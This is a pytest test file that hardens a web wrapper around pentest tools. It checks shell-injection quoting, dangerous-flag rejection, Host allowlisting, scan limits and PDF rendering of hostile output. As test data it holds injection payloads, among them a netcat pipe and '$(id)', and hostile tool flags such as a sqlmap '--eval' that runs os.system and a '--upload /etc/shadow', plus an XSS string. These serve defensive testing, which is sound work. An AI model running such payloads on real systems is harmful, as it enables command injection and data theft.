"""
Security hardening: free-form flags can't reach the shell, dangerous tool
flags are refused, PDFs survive markup in scan output, unknown Host headers
are refused, and scans are capped.
"""
import shlex

import pytest

import argsafety
import recon


# --------------------------------------------------------------------------- shell injection
@pytest.mark.parametrize("payload", ["; id", "-T4 && id", "$(id)", "`id`", "| nc 10.0.0.9 4444",
                                     "> /tmp/x", "-T4;id"])
@pytest.mark.parametrize("field", ["additional_args", "scan_type"])
def test_nmap_flag_fields_cannot_inject(client, fake_exec, field, payload):
    r = client.post("/api/tools/nmap", json={"target": "10.0.0.5", field: payload})
    assert r.status_code == 200, r.get_json()
    argv = shlex.split(fake_exec.commands[0])
    # Every word of the payload reaches nmap as a literal argument
    for word in shlex.split(payload):
        assert word in argv
    # and the shell sees no operator outside quotes
    unquoted = fake_exec.commands[0]
    for word in argv:
        unquoted = unquoted.replace(shlex.quote(word), "")
    assert not any(c in unquoted for c in ";&|$`><")


@pytest.mark.parametrize("tool, body", [
    ("gobuster", {"url": "http://10.0.0.5"}),
    ("dirb", {"url": "http://10.0.0.5"}),
    ("nikto", {"target": "10.0.0.5"}),
    ("sqlmap", {"url": "http://10.0.0.5/?id=1"}),
    ("hydra", {"target": "10.0.0.5", "service": "ssh", "username": "a", "password": "b"}),
    ("john", {"hash_file": "/tmp/h.txt"}),
    ("wpscan", {"url": "http://10.0.0.5"}),
    ("enum4linux", {"target": "10.0.0.5"}),
    ("nuclei", {"url": "http://10.0.0.5"}),
    ("ffuf", {"url": "http://10.0.0.5"}),
    ("feroxbuster", {"url": "http://10.0.0.5"}),
    ("smbmap", {"target": "10.0.0.5"}),
    ("subfinder", {"domain": "example.com"}),
    ("rustscan", {"target": "10.0.0.5"}),
])
def test_every_tool_quotes_additional_args(client, fake_exec, tool, body):
    r = client.post(f"/api/tools/{tool}", json={**body, "additional_args": "-v; touch /tmp/pwned"})
    assert r.status_code == 200, r.get_json()
    argv = shlex.split(fake_exec.commands[0])
    assert "-v;" in argv and "touch" in argv        # literal words, not a second command


def test_quoted_flag_values_stay_together(client, fake_exec):
    r = client.post("/api/tools/ffuf", json={"url": "http://10.0.0.5",
                                             "additional_args": '-H "Cookie: a=b; c=d" -mc 200'})
    assert r.status_code == 200
    assert "Cookie: a=b; c=d" in shlex.split(fake_exec.commands[0])


@pytest.mark.parametrize("args", ['-H "unclosed', "-T4\nid"])
def test_unparseable_args_are_400(client, fake_exec, args):
    r = client.post("/api/tools/nmap", json={"target": "10.0.0.5", "additional_args": args})
    assert r.status_code == 400
    assert fake_exec.commands == []


# --------------------------------------------------------------------------- dangerous tool flags
@pytest.mark.parametrize("tool, body, args", [
    ("nmap", {"target": "10.0.0.5"}, "-oN /root/.bashrc"),
    ("nmap", {"target": "10.0.0.5"}, "-oA out"),
    ("nmap", {"target": "10.0.0.5"}, "--script=/tmp/evil.nse"),
    ("nmap", {"target": "10.0.0.5"}, "--script ./evil.nse"),
    ("nmap", {"target": "10.0.0.5"}, "--datadir /tmp"),
    ("sqlmap", {"url": "http://10.0.0.5/?id=1"}, "--eval=__import__('os').system('id')"),
    ("sqlmap", {"url": "http://10.0.0.5/?id=1"}, "--output-dir /etc"),
    ("sqlmap", {"url": "http://10.0.0.5/?id=1"}, "--alert id"),
    ("sqlmap", {"url": "http://10.0.0.5/?id=1"}, "--tamper=/tmp/t.py"),
    ("nuclei", {"url": "http://10.0.0.5"}, "-code"),
    ("nuclei", {"url": "http://10.0.0.5"}, "-t /tmp/evil.yaml"),
    ("nuclei", {"url": "http://10.0.0.5"}, "-o /tmp/out"),
    ("ffuf", {"url": "http://10.0.0.5"}, "-input-cmd id"),
    ("feroxbuster", {"url": "http://10.0.0.5"}, "--output /tmp/x"),
    ("gobuster", {"url": "http://10.0.0.5"}, "-o /tmp/x"),
    ("nikto", {"target": "10.0.0.5"}, "-OUTPUT /tmp/x"),
    ("hydra", {"target": "10.0.0.5", "service": "ssh", "username": "a", "password": "b"}, "-o /tmp/x"),
    ("john", {"hash_file": "/tmp/h.txt"}, "--pot=/tmp/x"),
    ("smbmap", {"target": "10.0.0.5"}, "--upload /etc/shadow x"),
])
def test_dangerous_flags_are_rejected(client, fake_exec, tool, body, args):
    r = client.post(f"/api/tools/{tool}", json={**body, "additional_args": args})
    assert r.status_code == 400, r.get_json()
    assert "not allowed" in r.get_json()["error"]
    assert fake_exec.commands == []


def test_flag_value_split_across_nmap_fields_is_rejected(client, fake_exec):
    r = client.post("/api/tools/nmap", json={"target": "10.0.0.5", "scan_type": "--script",
                                             "additional_args": "/tmp/evil.nse"})
    assert r.status_code == 400


@pytest.mark.parametrize("tool, args", [
    ("nmap", "-sV --script vuln -T4"), ("nmap", "--script=http-* -p 80"),
    ("sqlmap", "--dbs --level=3 --risk=2"), ("nuclei", "-t http/cves/ -rl 50"),
    ("ffuf", "-mc 200,301 -fs 0"), ("hydra", "-V -f"), ("john", "--format=raw-md5"),
])
def test_normal_flags_still_work(tool, args):
    quoted, err = argsafety.safe_args(tool, args)
    assert err is None
    assert shlex.split(quoted) == shlex.split(args)


def test_recon_rejects_dangerous_step_flags():
    _, err = recon.normalize_options({"target": "10.0.0.5",
                                      "steps": [{"tool": "nmap", "args": "-sV -oN /tmp/x"}]})
    assert err and "not allowed" in err
    _, err = recon.normalize_options({"target": "10.0.0.5", "nmap_args": "--datadir /tmp"})
    assert err and "not allowed" in err


# --------------------------------------------------------------------------- scan_id / limits
def test_bad_scan_id_is_400(client, fake_exec):
    r = client.post("/api/tools/nmap", json={"target": "10.0.0.5", "scan_id": "../x y"})
    assert r.status_code == 400


def test_concurrent_scan_limit(client, fake_exec, server, monkeypatch):
    monkeypatch.setattr(server, "MAX_CONCURRENT_SCANS", 0)
    r = client.post("/api/tools/nmap", json={"target": "10.0.0.5"})
    assert r.status_code == 429
    assert fake_exec.commands == []


def test_scan_slot_is_freed(client, fake_exec, server):
    client.post("/api/tools/nmap", json={"target": "10.0.0.5"})
    assert server._tool_scans == set()


# --------------------------------------------------------------------------- Host header
@pytest.mark.parametrize("host, ok", [
    ("localhost:5001", True), ("127.0.0.1:5001", True), ("[::1]:5001", True),
    ("192.168.56.10:5001", True), ("10.0.0.5", True),
    ("evil.example", False), ("rebind.attacker.test:5001", False),
])
def test_host_header_allowlist(client, host, ok):
    r = client.get("/health", headers={"Host": host})
    assert (r.status_code != 403) is ok


def test_allowed_hosts_env(client, server, monkeypatch):
    monkeypatch.setattr(server, "ALLOWED_HOSTS", server.ALLOWED_HOSTS | {"kali.lab"})
    assert client.get("/health", headers={"Host": "kali.lab:5001"}).status_code == 200


def test_is_loopback(server):
    assert server.is_loopback("127.0.0.1") and server.is_loopback("::1")
    assert server.is_loopback("localhost")
    assert not server.is_loopback("0.0.0.0") and not server.is_loopback("192.168.1.5")


# --------------------------------------------------------------------------- PDF markup
def test_pdf_survives_markup_in_findings(server):
    if not server.REPORTLAB_AVAILABLE:
        pytest.skip("reportlab not installed")
    cmd = {"command": "nikto -h http://10.0.0.5/?a=1&b=2", "target": "http://10.0.0.5/?a=<b>",
           "stdout": "+ /<b>x</b> <unclosed", "stderr": "", "success": True, "return_code": 0,
           "duration": 1.0, "timestamp": "2026-01-01T00:00:00", "id": "x"}
    findings = {"supported": True, "summary": {"open_ports": 1},
                "ports": [{"port": "80", "proto": "tcp", "service": "http<", "version": "<a href='x'>",
                           "risk": "low"}],
                "findings": [{"severity": "high", "title": "<script>alert(1)</script>",
                              "detail": "<unclosed & broken"}]}
    pdf = server.build_scan_pdf(cmd, findings_data=findings)
    assert pdf.startswith(b"%PDF")


def test_pdf_report_endpoint_with_xss_output(client, fake_exec, server):
    if not server.REPORTLAB_AVAILABLE:
        pytest.skip("reportlab not installed")
    fake_exec.stdout = ("- Nikto v2.5.0\n+ Target IP: 10.0.0.5\n"
                        "+ /index.php?<script>alert(1)</script>: XSS found <unclosed\n")
    data = client.post("/api/tools/nikto", json={"target": "10.0.0.5"}).get_json()
    r = client.get(f"/api/history/{data['history_id']}/report")
    assert r.status_code == 200
    assert r.data.startswith(b"%PDF")


# --------------------------------------------------------------------------- missing input files
@pytest.mark.parametrize("tool, body", [
    ("feroxbuster", {"url": "http://10.0.0.5", "wordlist": "/nope/list.txt"}),
    ("gobuster", {"url": "http://10.0.0.5"}),
    ("dirb", {"url": "http://10.0.0.5"}),
    ("ffuf", {"url": "http://10.0.0.5"}),
    ("john", {"hash_file": "/tmp/h.txt"}),
    ("hydra", {"target": "10.0.0.5", "service": "ssh", "username": "a", "password_file": "/nope"}),
])
def test_missing_input_file_is_400(client, fake_exec, server, monkeypatch, tool, body):
    monkeypatch.setattr(server, "file_exists", lambda path: False)
    r = client.post(f"/api/tools/{tool}", json=body)
    assert r.status_code == 400
    assert "not found on the server" in r.get_json()["error"]
    assert fake_exec.commands == []


def test_hydra_with_inline_credentials_needs_no_file(client, fake_exec, server, monkeypatch):
    monkeypatch.setattr(server, "file_exists", lambda path: False)
    r = client.post("/api/tools/hydra", json={"target": "10.0.0.5", "service": "ssh",
                                              "username": "a", "password": "b"})
    assert r.status_code == 200


def test_recon_missing_wordlist_is_400(client, fake_exec, server, monkeypatch):
    monkeypatch.setattr(server, "file_exists", lambda path: False)
    r = client.post("/api/workflows/recon", json={"target": "10.0.0.5", "steps": ["nmap", "gobuster"]})
    assert r.status_code == 400
    assert "wordlist" in r.get_json()["error"]
